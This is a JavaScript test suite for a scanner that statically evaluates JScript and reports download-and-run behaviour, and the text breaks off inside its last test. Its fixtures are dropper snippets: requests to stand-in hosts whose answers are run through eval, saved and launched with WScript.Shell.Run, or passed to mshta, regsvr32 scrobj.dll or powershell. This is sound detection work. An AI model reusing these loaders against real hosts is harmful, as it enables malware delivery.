'use strict';
// script-effects.test.js — what a JScript evaluation says a script reaches
// outside itself (effects) and would need from outside (needs), and the
// download-and-run statement made from them (src/decoders/script-eval.js,
// `World`, `statements`; the Windows Script Host model in
// src/decoders/jscript-obfuscation.js), the finding and the report facts
// built from them. Hosts are made up (example.invalid); payloads are
// markers.

const test = require('node:test');
const assert = require('node:assert/strict');

const D = require('../../scripts/misc/deobf_depth.js');

const L = D.loadLoupe({});
const SE = L.ScriptEval;
const facts = require('../helpers/load-bundle.js');

// (Values made in the loader's realm, as plain data: `deepEqual` compares
// prototypes.)
const plain = (v) => JSON.parse(JSON.stringify(v));
function run(src, opts) {
  const b = SE.makeBudget(opts && opts.budget);
  const r = plain(L.JsEval.run([src], b, null, { self: opts && opts.self ? new TextEncoder().encode(src) : null, page: !!(opts && opts.page) })[0]);
  return { r, b, said: plain(SE.statements(r).map(s => s.text)) };
}
async function scan(src) {
  const d = new L.EncodedContentDetector();
  const bytes = new TextEncoder().encode(src);
  return d.scan(src, bytes, { fileType: 'js', formatTag: 'js' });
}
const evalFinding = (list) => {
  const out = [];
  const walk = (fs) => { for (const f of fs || []) { if (f && f.encoding === 'JScript deobfuscation') out.push(f); if (f) walk(f.innerFindings); } };
  walk(list);
  return out[0] || null;
};

// (IOC.PATTERN, as constants.js has it.)
const PATTERN = 'Pattern';
const XHR = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://dl.example.invalid/next', false); x.send();\n";

// ── Requests, and what is done with the answer ─────────────────────────────

test('effects: a request whose answer is run as code says so', () => {
  const { r, said } = run(XHR + 'eval(x.responseText);');
  const net = r.effects.filter(e => e.kind === 'net');
  assert.equal(net.length, 1);
  assert.deepEqual(net[0].args, ['GET', 'http://dl.example.invalid/next']);
  assert.equal(net[0].api, 'MSXML2.XMLHTTP.send');
  assert.equal(net[0].when, 'runs');
  const n = r.needs.find(x => x.kind === 'net');
  assert.equal(n.ask, 'GET http://dl.example.invalid/next');
  assert.deepEqual(said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)']);
});

test('effects: a file fetched, saved and started (WinHttp, ADODB.Stream, WScript.Shell.Run)', () => {
  const src = "var h = new ActiveXObject('WinHttp.WinHttpRequest.5.1'); h.Open('GET', 'https://dl.example.invalid/a', false); h.Send();\n"
    + "var s = new ActiveXObject('ADODB.Stream'); s.Type = 1; s.Open(); s.Write(h.ResponseBody); s.SaveToFile('C:\\\\Users\\\\Public\\\\a.js', 2); s.Close();\n"
    + "new ActiveXObject('WScript.Shell').Run('C:\\\\Users\\\\Public\\\\a.js');";
  const { r, said } = run(src);
  assert.deepEqual(r.effects.map(e => e.kind), ['net', 'write', 'exec']);
  assert.equal(r.effects[1].content, 'the answer to GET https://dl.example.invalid/a');
  assert.deepEqual(said, ['the answer to GET https://dl.example.invalid/a is saved to C:\\Users\\Public\\a.js and run (WScript.Shell.Run)']);
  // Handed to another program that starts it: what the script does is
  // start that program with a command line that names it.
  assert.deepEqual(run(src.replace("Run('C:", "Run('wscript C:")).said, ['the answer to GET https://dl.example.invalid/a is saved to C:\\Users\\Public\\a.js; the script then starts wscript with a command line that names it: wscript C:\\Users\\Public\\a.js (WScript.Shell.Run)']);
});

test('effects: an answer saved, read back, decoded by the script\'s own loop, saved again and run through GetFile().ShortPath', () => {
  const src = XHR
    + "var sh = new ActiveXObject('WScript.Shell'); var t = sh.ExpandEnvironmentStrings('%TEMP%') + '\\\\k';\n"
    + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile(t, 2); s.Close();\n"
    + "function rd(p) { var q = new ActiveXObject('ADODB.Stream'); q.Type = 2; q.Charset = '437'; q.Open(); q.LoadFromFile(p); var v = q.ReadText; q.Close(); return v; }\n"
    + "function dec(v) { var o = []; for (var i = 0; i < v.length; i++) o.push(v.charCodeAt(i) ^ 7); return o; }\n"
    + "function wr(p, a) { var q = new ActiveXObject('ADODB.Stream'); q.Type = 2; q.Charset = '437'; q.Open(); var w = ''; for (var i = 0; i < a.length; i++) w += String.fromCharCode(a[i]); q.WriteText(w); q.SaveToFile(p, 2); q.Close(); }\n"
    + "wr(t + '.dll', dec(rd(t)));\n"
    + "var fso = new ActiveXObject('Scripting.FileSystemObject'); sh.Run('rundll32 ' + fso.GetFile(t + '.dll').ShortPath + ',go');";
  const { r, said } = run(src);
  const w = r.effects.filter(e => e.kind === 'write');
  assert.deepEqual(w.map(e => e.args[0]), ['%TEMP%\\k', '%TEMP%\\k.dll']);
  assert.match(w[1].content, /^decoded from the answer to GET http:\/\/dl\.example\.invalid\/next$/);
  assert.deepEqual(said, ['the answer to GET http://dl.example.invalid/next is decoded by this script and saved to %TEMP%\\k.dll; the script then starts rundll32 with a command line that names it: rundll32 [%TEMP%\\k.dll],go (WScript.Shell.Run)']);
  // The environment variable is a need of its own, not a request.
  assert.ok(r.needs.some(n => n.kind === 'env' && n.ask === 'env TEMP'));
});

test('effects: Run expands %NAME% before the file it names is matched', () => {
  const src = XHR + "var p = new ActiveXObject('WScript.Shell').ExpandEnvironmentStrings('%APPDATA%\\\\u.exe');\n"
    + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile(p, 2);\n"
    + "new ActiveXObject('WScript.Shell').Run('%APPDATA%\\\\u.exe', 0);";
  assert.deepEqual(run(src).said, ['the answer to GET http://dl.example.invalid/next is saved to %APPDATA%\\u.exe and run (WScript.Shell.Run)']);
});

test('effects: an answer copied to another name and that copy run', () => {
  const src = XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\a.tmp', 2);\n"
    + "var f = new ActiveXObject('Scripting.FileSystemObject'); f.CopyFile('C:\\\\t\\\\a.tmp', 'C:\\\\t\\\\a.exe');\n"
    + "new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\a.exe');";
  assert.deepEqual(run(src).said, ['the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
});

test('effects: new Function, a string timer and GetObject("script:") run what they are given', () => {
  assert.deepEqual(run(XHR + 'new Function(x.responseText)();').said, ['the answer to GET http://dl.example.invalid/next is run as code (Function)']);
  assert.deepEqual(run(XHR + 'var k = x.responseText.split("").reverse().join(""); eval(k);').said,
    ['the answer to GET http://dl.example.invalid/next is decoded by this script and run as code (eval)']);
  const g = run("GetObject('script:https://sct.example.invalid/a.sct');");
  assert.deepEqual(g.said, ['the answer to GET https://sct.example.invalid/a.sct is run as code (GetObject)']);
  assert.equal(g.r.effects[0].kind, 'load');
});

test('effects: names of COM members are read in any case', () => {
  const src = "var x = WScript.CreateObject('Msxml2.XMLHTTP'); x.OPEN('GET', 'http://dl.example.invalid/c', false); x.Send(); eval(x.RESPONSETEXT);";
  assert.deepEqual(run(src).said, ['the answer to GET http://dl.example.invalid/c is run as code (eval)']);
});

test('effects: a chain: the second request is built from the first answer', () => {
  const src = XHR + "var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('POST', 'http://b.example.invalid/' + x.responseText.substr(0, 4), false); y.send('k=1'); eval(y.responseText);";
  const { r, said } = run(src);
  const first = r.needs.find(n => n.ask === 'GET http://dl.example.invalid/next');
  assert.ok(first.usedBy.some(u => u.sink === 'net' && u.how === 'decoded'), JSON.stringify(first.usedBy));
  const second = r.needs.find(n => n.kind === 'net' && n.ask.startsWith('POST '));
  assert.equal(second.ask, 'POST http://b.example.invalid/\u2026');
  assert.equal(second.request.body, 'k=1');
  assert.deepEqual(said, ['the answer to POST http://b.example.invalid/\u2026 is run as code (eval)']);
});

// ── What is not said ──────────────────────────────────────────────────────

test('not said: a fetch whose answer is only shown, compared or counted', () => {
  for (const tail of ['WScript.Echo(x.responseText);', 'if (x.responseText == "go") new ActiveXObject("WScript.Shell").Run("calc.exe");',
    'var n = x.responseText.length; new ActiveXObject("WScript.Shell").Run("ping -n " + (n > 3 ? "4" : "1") + " localhost");']) {
    const { r, said } = run(XHR + tail);
    assert.equal(r.effects[0].kind, 'net', tail);
    assert.deepEqual(said, [], tail);
  }
});

test('not said: a request in a function nothing calls is listed, not stated', () => {
  const { r, said } = run("function never() { var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://u.example.invalid/', false); x.send(); eval(x.responseText); }");
  assert.equal(r.effects[0].when, 'uncalled');
  assert.deepEqual(said, []);
});

test('said, as maybe: a request in a branch on something not known', () => {
  const { r, said } = run("if (WScript.Arguments.length > 0) { " + XHR + " eval(x.responseText); }");
  assert.equal(r.effects[0].when, 'may');
  assert.equal(said.length, 1);
});

test('not said: send before open throws, as the object does; no request is listed', () => {
  const { r, said } = run("var x = new ActiveXObject('MSXML2.XMLHTTP'); try { x.send(); eval(x.responseText); } catch (e) { var z = 'caught'; }");
  assert.equal(r.effects.length, 0);
  assert.deepEqual(said, []);
});

test('not said: a stream written before it is opened throws', () => {
  const src = XHR + "var s = new ActiveXObject('ADODB.Stream'); try { s.Write(x.responseBody); s.SaveToFile('C:\\\\a.exe'); } catch (e) {} new ActiveXObject('WScript.Shell').Run('C:\\\\a.exe');";
  const { r, said } = run(src);
  assert.ok(!r.effects.some(e => e.kind === 'write'));
  assert.deepEqual(said, []);
});

test('not said: a file the script wrote with its own text, then ran', () => {
  const src = "var f = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\t\\\\a.bat', true); f.WriteLine('echo marker'); f.Close();\n"
    + "new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\a.bat');";
  const { r, said } = run(src);
  assert.equal(r.effects[0].kind, 'write');
  assert.equal(r.effects[0].content, '13 characters of text the script built');
  assert.deepEqual(said, []);
});

test('not said: an address cut inside its host is not an indicator, and the ask says where it is not known', () => {
  const src = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://dl.exa' + WScript.Arguments(0), false); x.send(); eval(x.responseText);";
  const { r } = run(src);
  assert.equal(r.needs.find(n => n.kind === 'net').ask, 'GET http://dl.exa\u2026');
});

test('WScript.Quit on the script\'s way ends it: nothing after it is listed', () => {
  const { r } = run("WScript.Quit(0);\n" + XHR + 'eval(x.responseText);');
  assert.equal(r.effects.length, 0);
  assert.equal(r.counts.quit, true);
  // In a branch not known, it is passed over.
  const b = run("if (WScript.Arguments.length) WScript.Quit(0);\n" + XHR + 'eval(x.responseText);');
  assert.equal(b.r.effects.length, 1);
});

test('a polling loop on an asynchronous request ends, and Sleep is not counted as a call not followed', () => {
  const src = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://p.example.invalid/', true); x.send();\n"
    + 'while (x.readyState != 4) WScript.Sleep(50);\neval(x.responseText);';
  const { r, b, said } = run(src);
  assert.equal(r.stopped, null);
  assert.ok(b.steps < 200000, String(b.steps));
  assert.ok(!r.counts.notModeled.some(([n]) => /Sleep/.test(n)));
  assert.equal(said.length, 1);
});

// ── Reads of the script's own text ────────────────────────────────────────

test('self: a script that reads its own comment lines and runs them is read as a layer', () => {
  const src = [
    "//// var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://stage.example.invalid/x', false); x.send(); eval(x.responseText);",
    "var fso = new ActiveXObject('Scripting.FileSystemObject');",
    'var f = fso.OpenTextFile(WScript.ScriptFullName, 1);',
    "var code = '';",
    "while (!f.AtEndOfStream) { var l = f.ReadLine(); if (l.substr(0, 4) == '////') code += l.substr(4) + '\\n'; }",
    'f.Close();',
    'eval(code);',
  ].join('\r\n');
  const { r, said } = run(src, { self: true });
  assert.equal(r.layers.length, 1);
  assert.deepEqual(said, ['the answer to GET http://stage.example.invalid/x is run as code (eval)']);
  // Without the file's bytes (a decoded layer is not the file) its text is not known.
  const n = run(src);
  assert.equal(n.r.layers.length, 0);
  assert.deepEqual(n.said, []);
});

test('self: a file that is not ASCII is not read as text (the code page is not known)', () => {
  const src = "// caf\u00e9\nvar t = new ActiveXObject('Scripting.FileSystemObject').OpenTextFile(WScript.ScriptFullName).ReadAll(); eval(t.substr(0, 1));";
  const { r } = run(src, { self: true });
  assert.equal(r.layers.length, 0);
});

// ── The finding and the report ────────────────────────────────────────────

test('finding: the statement is a high detection row of its own and the finding\'s hint; the behaviour is a stub for the file', async () => {
  const src = "function k(s) { var o = ''; for (var i = 0; i < s.length; i++) o += String.fromCharCode(s.charCodeAt(i) - 1); return o; }\n"
    + "var x = new ActiveXObject(k('NTYNM3/YNMIUUQ')); x.open('GET', k('iuuq;00em/fybnqmf/jowbmje0b'), false); x.send(); eval(x.responseText);";
  const all = await scan(src);
  const f = evalFinding(all);
  assert.ok(f, 'a finding');
  assert.equal(f.severity, 'high');
  const row = f.iocs.find(i => i.type === PATTERN);
  assert.equal(row.url, 'Download and run: the answer to GET http://dl.example.invalid/a is run as code (eval)');
  assert.equal(row.severity, 'high');
  assert.match(f.hint, /^Download and run: /);
  const stub = all.find(x => x && x.encoding === 'script-behaviour');
  assert.ok(stub && stub._detectionOnly);
  assert.equal(stub._behaviour.effects[0].kind, 'net');
  assert.deepEqual(plain(stub._behaviour.statements), ['the answer to GET http://dl.example.invalid/a is run as code (eval)']);
});

test('finding: a plain dropper that says what it does in plain text still gets the statement', async () => {
  const f = evalFinding(await scan(XHR + 'eval(x.responseText);'));
  assert.ok(f);
  assert.ok(f.iocs.some(i => i.type === PATTERN && /^Download and run: /.test(i.url)));
});

test('finding: a fetch alone gives no detection row; what it does is still said', async () => {
  const all = await scan(XHR + 'WScript.Echo(x.responseText);');
  const f = evalFinding(all);
  assert.ok(!f || !f.iocs.some(i => i.type === PATTERN));
  const stub = all.find(x => x && x.encoding === 'script-behaviour');
  assert.ok(stub && stub._behaviour.effects.some(e => e.kind === 'net'));
});

test('finding: a library whose requests are only in functions nothing calls says nothing', async () => {
  const all = await scan("function get(u, cb) { var x = new ActiveXObject('Microsoft.XMLHTTP'); x.open('GET', u, true); x.onreadystatechange = function () { cb(x.responseText); }; x.send(null); }\nvar version = '1.0';");
  assert.ok(!all.some(x => x && x.encoding === 'script-behaviour'));
});

test('report facts: Behaviour, Next stage and Evaluation groups on the file node', () => {
  const RF = facts.loadModules(['src/constants.js', 'src/report-facts.js'], { expose: ['ReportFacts'] }).ReportFacts;
  const { r } = run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile('C:\\\\a.exe', 2); new ActiveXObject('WScript.Shell').Run('C:\\\\a.exe');");
  const b = { lang: 'js', effects: r.effects, needs: r.needs, statements: [], evaluation: { notModeled: [['host:x.y', 2]], dropped: 0 } };
  const out = RF.collect({ scriptBehaviour: [b] }, {});
  const g = Object.fromEntries(plain(out.groups).map(x => [x.key, x]));
  assert.deepEqual(g['script.behaviour'].columns, ['What', 'Call', 'Arguments', 'Runs', 'Holds or uses']);
  assert.deepEqual(g['script.behaviour'].rows.map(x => x[0]), ['request', 'writes a file', 'runs a command']);
  assert.equal(g['script.next'].rows[0][2], 'saved to C:\\a.exe; saved to C:\\a.exe and run');
  assert.ok(g['script.evaluation'].pairs.some(([k, v]) => k === 'Calls not followed' && v === 'host:x.y \u00d72'));
});

// ── Hostile ───────────────────────────────────────────────────────────────

test('hostile: thousands of requests, writes and environment reads stay within the caps', () => {
  const src = "var x = new ActiveXObject('MSXML2.XMLHTTP'); var sh = new ActiveXObject('WScript.Shell'); var s = new ActiveXObject('ADODB.Stream'); s.Open();\n"
    + "for (var i = 0; i < 20000; i++) { x.open('GET', 'http://h' + i + '.example.invalid/' + i, false); x.send(); s.SaveToFile('C:\\\\f' + i, 2); sh.ExpandEnvironmentStrings('%V' + i + '%'); sh.Run('c' + i); }";
  const t0 = Date.now();
  const { r } = run(src);
  assert.ok(Date.now() - t0 < 5000);
  // (A cap for each kind of call and of need; past it, counted, and one
  // need stands for the requests not listed.)
  for (const k of SE.EFFECT_KINDS) assert.ok(r.effects.filter(e => e.kind === k).length <= 64, k);
  for (const k of ['net', 'env']) assert.ok(r.needs.filter(n => n.kind === k && !n.unlisted).length <= 64, k);
  assert.ok(r.worldMore.effects.net > 0, JSON.stringify(r.worldMore));
  const more = r.needs.find(n => n.unlisted && n.kind === 'net');
  assert.ok(more && more.count > 0 && more.ask === 'an answer that is not listed');
});

test('hostile: a megabyte URL, header and command are cut in what is said', () => {
  const big = "var u = 'http://big.example.invalid/' + new Array(1 << 20).join('A');\n";
  const src = big + "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', u, false); x.setRequestHeader('X-' + u, u); x.send(u); eval(x.responseText); new ActiveXObject('WScript.Shell').Run(u);";
  const { r } = run(src);
  for (const e of r.effects) for (const a of e.args) assert.ok(a.length <= 2049, String(a.length));
  for (const n of r.needs) assert.ok(n.ask.length <= 4200, String(n.ask.length));
  let total = 0;
  for (const e of r.effects) for (const a of e.args) total += a.length;
  assert.ok(total < 300 * 1024);
});

test('hostile: the model\'s own state cannot be written by the script', () => {
  const src = XHR + "x['\\u0000need'] = 'x'; x['\\u0000req'] = 1; var s = new ActiveXObject('ADODB.Stream'); s['\\u0000open'] = true; s['\\u0000buf'] = x.responseBody;\n"
    + "try { s.SaveToFile('C:\\\\a.exe'); } catch (e) {} new ActiveXObject('WScript.Shell').Run('C:\\\\a.exe');";
  const { r, said } = run(src);
  assert.ok(!r.effects.some(e => e.kind === 'write'));
  assert.deepEqual(said, []);
});

test('hostile: a loop that reads and writes the answer back and forth settles', () => {
  const src = XHR + "var v = x.responseText; for (var i = 0; i < v.length; i++) { v = v.substr(1) + v.charAt(0); if (v.length > 9) v = v + v; } eval(v);";
  const t0 = Date.now();
  const { said } = run(src);
  assert.ok(Date.now() - t0 < 5000);
  assert.equal(said.length, 1);
});

test('a page\'s onload handler runs once its scripts have, as the page calls it; Windows Script Host never calls one', () => {
  const src = "function main() { new ActiveXObject('WScript.Shell').Run('cmd /c echo marker', 0); } window.onload = main;";
  const { r } = run(src, { page: true });
  assert.equal(r.effects.length, 1);
  assert.equal(r.effects[0].when, 'runs');
  // (In a .js run by Windows Script Host, `onload` is a name like another.)
  assert.equal(run(src).r.effects[0].when, 'uncalled');
  const w = run('function onload() { ' + XHR + ' eval(x.responseText); }');
  assert.deepEqual(w.said, []);
  assert.equal(w.r.effects[0].when, 'uncalled');
});

test('XMLHTTP calls its onreadystatechange handler when a synchronous request is sent; a check on its status depends on the answer alone', () => {
  const src = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.onreadystatechange = function () { if (x.readyState == 4 && x.status == 200) { var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\u.exe', 2); new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\u.exe'); } };\n"
    + "x.open('GET', 'http://h.example.invalid/u', false); x.send();";
  assert.deepEqual(run(src).said, ['the answer to GET http://h.example.invalid/u is saved to C:\\t\\u.exe and run, depending on the answer (WScript.Shell.Run)']);
});

test('a request opened in a branch not known and sent after it is the request it may be', () => {
  const src = "var x = new ActiveXObject('MSXML2.XMLHTTP'); if (Math.random() > 0.5) x.open('GET', 'http://a.example.invalid/1', false); else x.open('GET', 'http://b.example.invalid/2', false); x.send(); eval(x.responseText);";
  const { r, said } = run(src);
  assert.deepEqual(r.effects.filter(e => e.kind === 'net').map(e => e.args[1]).sort(), ['http://a.example.invalid/1', 'http://b.example.invalid/2']);
  assert.equal(said.length, 2);
});

test('a path built twice on the same random name names the same file; a different random name does not', () => {
  const head = XHR + "var f = new ActiveXObject('Scripting.FileSystemObject'); var d = f.GetSpecialFolder(2); var n = f.GetTempName(); var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile(d + '\\\\' + n, 2);\n";
  assert.equal(run(head + "new ActiveXObject('WScript.Shell').Run('cmd /c ' + d + '\\\\' + n);").said.length, 1);
  assert.equal(run(head + "new ActiveXObject('WScript.Shell').Run('cmd /c ' + d + '\\\\' + f.GetTempName());").said.length, 0);
  assert.equal(run(head + "new ActiveXObject('WScript.Shell').Run('cmd /c ' + d + '\\\\' + Math.random());").said.length, 0);
});

test('COM converts a string handed to a number or a boolean parameter', () => {
  const src = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://s.example.invalid/', '0'); x.send(); var r = x.readyState; var f = new ActiveXObject('Scripting.FileSystemObject').GetSpecialFolder('2') + '\\\\a.exe'; new ActiveXObject('WScript.Shell').Run(f);";
  const { r } = run(src);
  assert.equal(r.effects.find(e => e.kind === 'exec').args[0], '%TMP%\\a.exe');
});

test('a call that reaches outside may throw: the catch that holds the download runs, as a branch', () => {
  const src = "var f = new ActiveXObject('Scripting.FileSystemObject'); try { f.GetFile('C:\\\\marker.txt'); } catch (e) { " + XHR + " eval(x.responseText); }";
  const { r, said } = run(src);
  assert.equal(r.effects.find(e => e.kind === 'net').when, 'may');
  assert.equal(said.length, 1);
});

test('a decoder keyed on a registry value says it needs that value', async () => {
  const src = "var k = new ActiveXObject('WScript.Shell').RegRead('HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\SystemRoot'); var c = ''; var d = 'MARKER'; for (var i = 0; i < d.length; i++) c += String.fromCharCode(d.charCodeAt(i) ^ k.charCodeAt(i % k.length)); eval(c);";
  const { r } = run(src);
  const n = r.needs.find(x => x.kind === 'registry');
  assert.equal(n.ask, 'registry HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SystemRoot');
  assert.ok(n.usedBy.some(u => u.sink === 'eval' && u.how === 'decoded'));
  const all = await scan(src);
  assert.ok(all.some(x => x && x.encoding === 'script-behaviour'));
});

test('a file is matched by its whole path: not the end of a longer one, not the start of a longer name', () => {
  const head = XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile('a.exe', 2);\n";
  assert.equal(run(head + "new ActiveXObject('WScript.Shell').Run('C:\\\\x\\\\a.exe');").said.length, 0);
  assert.equal(run(head + "new ActiveXObject('WScript.Shell').Run('a.exe.bak');").said.length, 0);
  assert.equal(run(head + "new ActiveXObject('WScript.Shell').Run('cmd /c \"a.exe\"');").said.length, 1);
});

// ── What runs, and what only depends on the answer ────────────────────────

const SAVE = (p) => "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile('" + p + "', 2); s.Close();\n";
const SH = "var sh = new ActiveXObject('WScript.Shell');\n";

test('a command line\'s program is its first word, quoted or up to the first blank; nothing else of the line is read', () => {
  const word = (line) => { const w = SE.progWord(Array.isArray(line) ? line : [line]); return plain([w.prog.join(''), w.rest.join('')]); };
  assert.deepEqual(word('notepad C:\\t\\a'), ['notepad', 'C:\\t\\a']);
  assert.deepEqual(word('  "C:\\Program Files\\a.exe" /s'), ['C:\\Program Files\\a.exe', ' /s']);
  assert.deepEqual(word('cmd /c del C:\\t\\a & C:\\t\\b'), ['cmd', '/c del C:\\t\\a & C:\\t\\b']);
  assert.deepEqual(word('C:\\t\\a.exe'), ['C:\\t\\a.exe', '']);
  assert.deepEqual(word(['C:\\t\\', 'x', '.exe y']), ['C:\\t\\x.exe', 'y']);
});

test('handed to another program: a saved answer a command line names is said as that, a medium row (notepad, del, type, cmd)', () => {
  const A = 'the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a; the script then starts ';
  for (const [cmd, want] of [
    ['notepad C:\\\\t\\\\a', 'notepad with a command line that names it: notepad C:\\t\\a'],
    ['cmd /c del C:\\\\t\\\\a', 'cmd with a command line that names it: cmd /c del C:\\t\\a'],
    ['cmd /c type C:\\\\t\\\\a > nul', 'cmd with a command line that names it: cmd /c type C:\\t\\a > nul'],
    ['cmd /c C:\\\\t\\\\a', 'cmd with a command line that names it: cmd /c C:\\t\\a'],
    ['cmd /c start "C:\\\\t\\\\a"', 'cmd with a command line that names it: cmd /c start "C:\\t\\a"'],
    ['cmd /c C:\\\\t\\\\check.exe && C:\\\\t\\\\a', 'cmd with a command line that names it: cmd /c C:\\t\\check.exe && C:\\t\\a'],
  ]) assert.deepEqual(run(XHR + SAVE('C:\\\\t\\\\a') + SH + "sh.Run('" + cmd + "');").said, [A + want + ' (WScript.Shell.Run)'], cmd);
  // Not the end of a longer path, nor the start of a longer name.
  for (const cmd of ['notepad C:\\\\u\\\\C:\\\\t\\\\a', 'notepad C:\\\\t\\\\ab', 'notepad xC:\\\\t\\\\a']) assert.deepEqual(run(XHR + SAVE('C:\\\\t\\\\a') + SH + "sh.Run('" + cmd + "');").said, [], cmd);
});

test('handed to another program: the answer in a command line, not as its whole program, is said as that, a medium row', async () => {
  const B = 'the script then starts ';
  const H = ' with a command line that holds the answer to GET http://dl.example.invalid/next: ';
  for (const [t, want] of [
    // (A launcher given it as its file or address.)
    ["sh.Run('wscript ' + x.responseText);", 'wscript' + H + 'wscript [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('mshta ' + x.responseText);", 'mshta' + H + 'mshta [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('regsvr32 /s /i:' + x.responseText + ' scrobj.dll');", 'regsvr32' + H + 'regsvr32 /s /i:[the answer to GET http://dl.example.invalid/next] scrobj.dll'],
    // (An interpreter given it as its code.)
    ["sh.Run('powershell -nop -c ' + x.responseText, 0);", 'powershell' + H + 'powershell -nop -c [the answer to GET http://dl.example.invalid/next]'],
    // (cmd.exe's line, whatever is around it: what cmd.exe does with it
    // is cmd.exe's.)
    ["sh.Run('cmd /c exit 1 && ' + x.responseText);", 'cmd' + H + 'cmd /c exit 1 && [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c echo ok || ' + x.responseText);", 'cmd' + H + 'cmd /c echo ok || [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c rem & ' + x.responseText);", 'cmd' + H + 'cmd /c rem & [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c echo ^& ' + x.responseText);", 'cmd' + H + 'cmd /c echo ^& [the answer to GET http://dl.example.invalid/next]'],
    ["sh.Run('cmd /c echo \"log & ' + x.responseText + '\" >> C:\\\\t\\\\log.txt');", 'cmd' + H + 'cmd /c echo "log & [the answer to GET http://dl.example.invalid/next]" >> C:\\t\\log.txt'],
    ["sh.Run('cmd /c echo ' + x.getResponseHeader('Date') + ' > C:\\\\t\\\\log.txt');", 'cmd' + H + 'cmd /c echo [the answer to GET http://dl.example.invalid/next] > C:\\t\\log.txt'],
    // (Part of its program's name.)
    ["sh.Run('C:\\\\t\\\\' + x.responseText + '.exe');", 'C:\\t\\[the answer to GET http://dl.example.invalid/next].exe' + H + 'C:\\t\\[the answer to GET http://dl.example.invalid/next].exe'],
  ]) assert.deepEqual(run(XHR + SH + t).said, [B + want + ' (WScript.Shell.Run)'], t);
  // Never "saved to" a file that is not there.
  assert.ok(!run(XHR + SH + "sh.Run('wscript ' + x.responseText);").said[0].includes('saved'));
  // The whole command line, or its whole program: run as a command, high.
  assert.deepEqual(run(XHR + SH + 'sh.Run(x.responseText);').said, ['the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)']);
  assert.deepEqual(run(XHR + SH + "sh.Run(x.responseText + ' /s');").said, ['the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)']);
  // The row: medium; the line shown is cut and its control characters escaped.
  const f = evalFinding(await scan(XHR + SH + "sh.Run('mshta ' + x.responseText);"));
  const row = f.iocs.find(i => i.type === PATTERN);
  assert.equal(row.severity, 'medium');
  const long = run(XHR + SH + "sh.Run('cmd /c echo \\n" + 'A'.repeat(400) + "' + x.responseText);").said[0];
  assert.ok(long.length < 400, String(long.length));
  assert.ok(!/[\n]/.test(long) && long.includes('\\x0a'), long);
});

test('opened: a saved file started as the program whose extension does not run is opened, a medium row', async () => {
  const A = 'the answer to GET http://dl.example.invalid/next is saved to ';
  for (const p of ['readme.txt', 'a.html', 'a.pdf', 'a.jpg', 'a.ps1', 'a']) {
    assert.deepEqual(run(XHR + SAVE('C:\\\\t\\\\' + p) + SH + "sh.Run('C:\\\\t\\\\" + p + "');").said, [A + 'C:\\t\\' + p + ' and opened (WScript.Shell.Run)'], p);
  }
  for (const p of ['a.exe', 'a.EXE', 'a.scr', 'a.js', 'a.vbs', 'a.hta', 'a.bat', 'a.cmd', 'a.msi', 'a.lnk']) {
    assert.deepEqual(run(XHR + SAVE('C:\\\\t\\\\' + p) + SH + "sh.Run('C:\\\\t\\\\" + p + "');").said, [A + 'C:\\t\\' + p + ' and run (WScript.Shell.Run)'], p);
  }
  assert.deepEqual(run(XHR + SAVE('C:\\\\t\\\\a.pdf') + "new ActiveXObject('Shell.Application').ShellExecute('C:\\\\t\\\\a.pdf');").said, [A + 'C:\\t\\a.pdf and opened (Shell.Application.ShellExecute)']);
  const f = evalFinding(await scan(XHR + SAVE('C:\\\\t\\\\readme.txt') + SH + "sh.Run('C:\\\\t\\\\readme.txt');"));
  assert.equal(f.iocs.find(i => i.type === PATTERN).severity, 'medium');
});

test('not said: what only depends on the answer (its length, a comparison, a number read from it, a bit choosing a fixed command)', () => {
  const tails = [
    "sh.Run('ping -n ' + x.responseText.length + ' 127.0.0.1');",
    "sh.Run('cmd /c echo ' + (x.responseText == 'ok') + ' > C:\\\\t\\\\l.txt');",
    "sh.Run('timeout /t ' + parseInt(x.responseText, 10));",
    "var k = x.responseText.charCodeAt(0) & 1; sh.Run(['calc.exe', 'notepad.exe'][k]);",
    "eval(x.responseText.indexOf('a'));",
